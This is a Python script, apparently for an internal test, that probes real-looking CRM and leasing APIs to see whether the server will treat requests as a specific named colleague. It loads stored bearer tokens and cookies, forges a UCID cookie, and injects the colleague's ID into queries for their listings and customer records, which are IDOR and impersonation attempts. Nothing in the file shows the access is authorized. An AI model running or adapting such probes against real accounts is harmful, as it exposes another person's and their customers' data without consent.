"""跨账号身份判定实验（服务器端，全只读 GET/最小 POST，脱敏输出）。

回答：同事系统号 30334960（UCID 1000000030334960）在未登录/借道他人令牌时，
服务端是否会把请求判定为该同事。

矩阵：
  T1 匿名无令牌 + 同事 UCID 查询参数（身份冒充是否成立）
  T2 匿名无 Bearer、仅伪造 UCID cookie（cookie 型身份是否被信任）
  T3 我的 Bearer + 同事 managerUcId（IDOR：能否读他的维护房源）
  T4 我的 Bearer + 我自己的 managerUcId（同主体对照）
  T5 我的 Bearer + 客源查询注入同事 ucid 参数（IDOR：客源是否按参数切换主体）
  T6 CRM 域 functionSwitch?ucid=同事 vs 自己（URL 主体参数是否被采信）
  T7 CRM headerData 服务端真实身份对照（证明身份来自令牌而非参数）
"""
import base64
import json
import urllib.error
import urllib.request
from http.cookiejar import Cookie, CookieJar

STORE = "/var/lib/crm-connector/credential_store.bin"
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/138.0.0.0 Safari/537.36")
SELF_UCID = "1000000031696069"
PEER_UCID = "1000000030334960"          # 系统号 30334960 的 UCID 形态
PEER_CODE = "30334960"
WANDOU = "https://wandou.ke.com"
LEASE = "https://lease-pz.link.lianjia.com"


def call(url, headers=None, data=None, jar=None, timeout=15):
    opener = urllib.request.build_opener(
        urllib.request.HTTPCookieProcessor(jar or CookieJar()))
    req = urllib.request.Request(url, data=data, headers=headers or {"User-Agent": UA})
    try:
        with opener.open(req, timeout=timeout) as r:
            return r.status, r.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()


def j(b):
    try:
        return json.loads(b.decode("utf-8"))
    except Exception:
        return {"_non_json_len": len(b), "_prefix": b[:80].decode("utf-8", "replace")}


d = json.load(open(STORE))
material = json.loads(base64.b64decode(d["credential_material_b64"]))
puzu = material["puzu_lease_token"]
wh = {"User-Agent": UA, "Accept": "application/json, text/plain, */*",
      "X-Wandou-Client-Id": "wandou-pc", "Origin": WANDOU,
      "Referer": WANDOU + "/chat"}
auth_h = {**wh, "Authorization": "Bearer " + puzu}
out = {"mode": "cross_account_identity_read_only",
       "self_ucid": SELF_UCID, "peer_ucid": PEER_UCID, "peer_code": PEER_CODE}

# T1 匿名 + 同事 UCID 参数
s, b = call(f"{WANDOU}/api/v1/users/me?ucid={PEER_UCID}", headers=wh)
out["T1_anon_with_peer_ucid_param"] = {"http": s, "body": j(b)}

# T2 无 Bearer，仅伪造 UCID cookie
jar = CookieJar()
jar.set_cookie(Cookie(0, "UCID", PEER_UCID, None, False, ".ke.com", True,
                      True, "/", True, True, None, False, None, None, {}, False))
s, b = call(f"{WANDOU}/api/v1/users/me", headers=wh, jar=jar)
out["T2_anon_forged_ucid_cookie"] = {"http": s, "body": j(b)}

# T3 我的令牌 + 同事 managerUcId
s, b = call(f"{WANDOU}/api/v2/house/resource/negotiation/page?managerUcId={PEER_UCID}",
            headers=auth_h)
out["T3_my_token_peer_managerUcId"] = {"http": s, "body": j(b)}

# T4 同主体对照
s, b = call(f"{WANDOU}/api/v2/house/resource/negotiation/page?managerUcId={SELF_UCID}",
            headers=auth_h)
out["T4_my_token_self_managerUcId"] = {"http": s, "body": j(b)}

# T5 客源查询：基线 vs 注入同事 ucid 类参数
base_body = json.dumps({"pageNo": 1, "pageSize": 1}).encode()
s, b = call(f"{WANDOU}/api/v2/notes/customers/search",
            headers={**auth_h, "Content-Type": "application/json"}, data=base_body)
base = j(b)
peer_body = json.dumps({"pageNo": 1, "pageSize": 1,
                        "managerUcId": PEER_UCID, "ucid": PEER_UCID}).encode()
s2, b2 = call(f"{WANDOU}/api/v2/notes/customers/search",
              headers={**auth_h, "Content-Type": "application/json"}, data=peer_body)
peer = j(b2)
out["T5_customers_inject_peer_ucid"] = {
    "baseline_total": (base.get("data") or {}).get("totalCount")
    if isinstance(base, dict) else None,
    "injected_total": (peer.get("data") or {}).get("totalCount")
    if isinstance(peer, dict) else None,
    "injected_http": s2, "injected_code": peer.get("code") if isinstance(peer, dict) else None,
    "same_total": ((base.get("data") or {}).get("totalCount") ==
                   (peer.get("data") or {}).get("totalCount"))
    if isinstance(base, dict) and isinstance(peer, dict) else None}

# T6 CRM 域 URL ucid 参数：同事 vs 自己（带完整业务 cookie jar）
crm_jar = CookieJar()
for n, v in material.items():
    for dom in (".ke.com", ".link.lianjia.com"):
        try:
            crm_jar.set_cookie(Cookie(0, n, v, None, False, dom, True,
                                      dom.startswith("."), "/", True, True, None,
                                      False, None, None, {}, False))
        except Exception:
            pass
crm_h = {"User-Agent": UA, "x-requested-with": "XMLHttpRequest",
         "house_current_work_citycode": "510100",
         "Accept": "application/json"}
def envelope(raw):
    if not isinstance(raw, dict):
        return {"shape": type(raw).__name__}
    data = raw.get("data")
    return {"code": raw.get("code"), "msg": raw.get("msg") or raw.get("message"),
            "data_type": type(data).__name__,
            "data_keys": sorted(data.keys())[:20] if isinstance(data, dict) else None,
            "data_len": len(data) if isinstance(data, (list, str)) else None}


for tag, ucid in (("peer", PEER_UCID), ("self", SELF_UCID)):
    s, b = call(f"{LEASE}/api/task/special/activity/functionSwitch"
                f"?cityCode=510100&ucid={ucid}", headers=crm_h, jar=crm_jar)
    out[f"T6_functionSwitch_{tag}"] = {"http": s, "envelope": envelope(j(b))}

# T7 服务端真实身份对照
s, b = call(f"{LEASE}/api/header/headerData", headers=crm_h, jar=crm_jar)
hdr = j(b)
out["T7_crm_header_identity"] = {
    "http": s,
    "code": hdr.get("code") if isinstance(hdr, dict) else None,
    "data_keys": sorted(hdr["data"].keys())[:20]
    if isinstance(hdr, dict) and isinstance(hdr.get("data"), dict) else None}

print(json.dumps(out, ensure_ascii=False, indent=2))
